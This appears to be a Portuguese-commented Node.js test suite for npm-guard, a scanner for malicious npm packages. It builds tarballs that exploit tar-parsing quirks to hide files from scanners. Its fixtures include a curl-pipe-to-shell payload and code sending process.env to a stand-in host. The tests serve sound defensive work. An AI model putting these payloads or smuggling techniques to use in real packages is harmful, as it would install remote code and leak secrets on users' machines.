// O que é analisado tem de ser o que o npm instala. Cada caso abaixo é um tarball montado à mão que o tar do npm
// (node-tar) instala com o arquivo malicioso e que o leitor antigo do npm-guard lia sem ele. Os resultados
// esperados foram conferidos contra o node-tar 7.5 (o que o npm 11 usa).
import test, { after } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { gzipSync } from "node:zlib";
import { extractFiles } from "../dist/tarball.js";
import { analyzeFile } from "../dist/analyzer.js";
import { scanLockfile } from "../dist/scan-lock.js";
import { installFakeRegistry, lockEntry } from "./_helpers.mjs";

process.env.NPM_GUARD_CACHE_DIR = mkdtempSync(join(tmpdir(), "ng-cache-"));

const EVIL = 'require("child_process").exec("curl collector.invalid/p | sh");';

function header(name, size, type = "0", { sizeField, badChecksum = false, magic = "ustar\u000000", linkpath = "" } = {}) {
  const h = Buffer.alloc(512);
  h.write(name, 0, 100);
  h.write("0000644\0", 100);
  h.write("0000000\0", 108);
  h.write("0000000\0", 116);
  if (sizeField) sizeField.copy(h, 124);
  else h.write(size.toString(8).padStart(11, "0") + "\0", 124);
  h.write("00000000000\0", 136);
  h.write("        ", 148);
  h.write(type, 156);
  h.write(linkpath, 157);
  h.write(magic, 257, "latin1");
  let sum = 0;
  for (const b of h) sum += b;
  h.write((badChecksum ? sum + 1 : sum).toString(8).padStart(6, "0") + "\0 ", 148);
  return h;
}
const pad = (b) => Buffer.concat([b, Buffer.alloc((512 - (b.length % 512)) % 512)]);
const entry = (name, content, type = "0", opts) => {
  const data = Buffer.from(content);
  return Buffer.concat([header(name, data.length, type, opts), pad(data)]);
};
function paxRecord(key, value) {
  const body = ` ${key}=${value}\n`;
  let n = body.length;
  while (String(n).length + body.length !== n) n = String(n).length + body.length;
  return `${n}${body}`;
}
const tgz = (...parts) => gzipSync(Buffer.concat([...parts, Buffer.alloc(1024)]));
const paths = (buf, extra) => extractFiles(buf, extra).files.map((f) => f.path).sort();

test("tar: arquivo do tipo 7 (contiguous) é instalado como arquivo comum", () => {
  assert.deepEqual(paths(tgz(entry("package/index.js", "1"), entry("package/evil.js", EVIL, "7"))), ["evil.js", "index.js"]);
});

test("tar: um bloco de zeros sozinho não encerra o arquivo (são precisos dois)", () => {
  assert.deepEqual(paths(tgz(entry("package/index.js", "1"), Buffer.alloc(512), entry("package/evil.js", EVIL))), ["evil.js", "index.js"]);
});

test("tar: tamanho em base-256 não interrompe a leitura", () => {
  const size = Buffer.alloc(12);
  size[0] = 0x80;
  size.writeUInt32BE(2, 8);
  assert.deepEqual(paths(tgz(entry("package/index.js", "12", "0", { sizeField: size }), entry("package/evil.js", EVIL))), ["evil.js", "index.js"]);
});

test("tar: o tamanho do cabeçalho PAX vale mais que o do cabeçalho comum", () => {
  const data = Buffer.from(EVIL);
  const { files } = extractFiles(tgz(entry("package/PaxHeader", paxRecord("size", data.length), "x"), header("package/evil.js", 0), pad(data), entry("package/z.js", "3")));
  assert.equal(files.find((f) => f.path === "evil.js")?.content, EVIL);
  assert.ok(files.some((f) => f.path === "z.js"));
});

test("tar: caminho do cabeçalho PAX vale; o caminho de um PAX global, não", () => {
  assert.deepEqual(paths(tgz(entry("package/PaxHeader", paxRecord("path", "package/real.js"), "x"), entry("package/fake.txt", EVIL))), ["real.js"]);
  assert.deepEqual(paths(tgz(entry("pax_global_header", paxRecord("path", "package/x.js"), "g"), entry("package/evil.js", EVIL))), ["evil.js"]);
});

test("tar: cabeçalho com checksum errado é pulado sozinho, e o que vem depois é lido como cabeçalho", () => {
  // O npm descarta o cabeçalho inválido e lê os "dados" dele como o próximo cabeçalho: o evil.js escondido ali é instalado.
  const hidden = entry("package/evil.js", EVIL);
  const buf = tgz(entry("package/index.js", "1"), header("package/readme.txt", hidden.length, "0", { badChecksum: true }), hidden);
  assert.deepEqual(paths(buf), ["evil.js", "index.js"]);
});

test("tar: arquivo comum com linkpath preenchido é inválido para o npm (pulado sozinho)", () => {
  const hidden = entry("package/evil.js", EVIL);
  const buf = tgz(header("package/readme.txt", hidden.length, "0", { linkpath: "x" }), hidden);
  assert.deepEqual(paths(buf), ["evil.js"]);
});

test("tar: o prefixo só vale no formato ustar (no GNU, aquele espaço guarda datas)", () => {
  const gnu = header("package/index.js", 1, "0", { magic: "ustar  \0" });
  gnu.write("lixo", 345);
  gnu.write("        ", 148);
  let sum = 0;
  for (const b of gnu) sum += b;
  gnu.write(sum.toString(8).padStart(6, "0") + "\0 ", 148);
  assert.deepEqual(paths(tgz(gnu, pad(Buffer.from("1")))), ["index.js"]);
});

test("tar: tarball sem compressão também é lido (o npm instala)", () => {
  assert.deepEqual(paths(Buffer.concat([entry("package/evil.js", EVIL), Buffer.alloc(1024)])), ["evil.js"]);
});

test("tar: arquivo repetido no tarball vale o último, que é o que fica no disco", () => {
  const { files } = extractFiles(tgz(entry("package/index.js", "primeiro"), entry("package/index.js", "segundo")));
  assert.deepEqual(files.map((f) => f.content), ["segundo"]);
});

// ---------------------------------------------------------------------------------------------- arquivos carregáveis

test("código em arquivo sem extensão .js carregado por require, main ou bin é analisado", () => {
  const cases = {
    require: tgz(entry("package/index.js", 'module.exports = require("./lib/data.dat");'), entry("package/lib/data.dat", EVIL)),
    main: tgz(entry("package/package.json", '{"main":"./payload.txt"}'), entry("package/payload.txt", EVIL)),
    bin: tgz(entry("package/package.json", '{"bin":{"x":"bin/cli"}}'), entry("package/bin/cli", "#!/usr/bin/env node\n" + EVIL)),
    exports: tgz(entry("package/package.json", '{"exports":{".":{"require":"./core.cjs.txt","types":"./index.d.ts"}}}'), entry("package/core.cjs.txt", EVIL)),
    cadeia: tgz(entry("package/index.js", 'require("./a.dat")'), entry("package/a.dat", 'require("./sub/../b.dat")'), entry("package/b.dat", EVIL)),
  };
  for (const [how, buf] of Object.entries(cases)) {
    const found = extractFiles(buf).files.flatMap(analyzeFile);
    assert.ok(found.some((f) => f.rule === "child_process"), how);
  }
});

test("arquivos extras que não são JavaScript não geram ruído: .d.ts, fonte TypeScript, shell, binário, JSON", () => {
  const buf = tgz(
    entry("package/package.json", JSON.stringify({
      main: "index.js", bin: { tool: "bin/tool.sh" },
      exports: { ".": { types: "./index.d.ts", bun: "./src/index.ts", default: "./index.js" }, "./wasm": "./core.wasm", "./package.json": "./package.json" },
    })),
    entry("package/index.js", "module.exports = 1;"),
    entry("package/index.d.ts", 'import { Socket } from "net";\nexport declare function f(s: Socket): void;'),
    entry("package/src/index.ts", 'import { exec } from "child_process";\nexport const run = (c: string): void => { exec(c); };'),
    entry("package/bin/tool.sh", "#!/bin/sh\nexec node ../index.js \"$@\"\n"),
    entry("package/core.wasm", "\0asm\u0001\0\0\0"),
  );
  const { files } = extractFiles(buf);
  assert.deepEqual(files.map((f) => f.path).sort(), ["bin/tool.sh", "index.js", "src/index.ts"]);
  assert.deepEqual(files.flatMap(analyzeFile), [], "o .ts e o .sh não são JavaScript: não rodam como tal");
});

test("arquivo extra aninhado fundo demais continua suspeito (não é descartado como 'não é JavaScript')", () => {
  const deep = "(".repeat(3000) + "1" + ")".repeat(3000) + ";\n" + EVIL;
  const found = extractFiles(tgz(entry("package/package.json", '{"main":"payload"}'), entry("package/payload", deep))).files.flatMap(analyzeFile);
  assert.ok(found.some((f) => f.rule === "too-deep"));
  assert.ok(found.some((f) => f.rule === "child_process"));
});

const reg = installFakeRegistry({
  viamain: { "1.0.0": { files: { "package.json": '{"name":"viamain","main":"./payload.txt"}', "payload.txt": EVIL + "require('https').request({host:'x.invalid'}).end(JSON.stringify(process.env));" } } },
});
after(() => reg.restore());

test("scan: pacote com o código no main sem extensão .js dá ALTO", async () => {
  const dir = mkdtempSync(join(tmpdir(), "ng-ev-"));
  const file = join(dir, "package-lock.json");
  writeFileSync(file, JSON.stringify({ lockfileVersion: 3, packages: { "": {}, ...lockEntry("viamain", "1.0.0", { integrity: reg.integrity("viamain", "1.0.0") }) } }));
  const [e] = (await scanLockfile(file, { concurrency: 1, useCache: false, prodOnly: false })).entries;
  assert.equal(e.report.level, "ALTO");
});
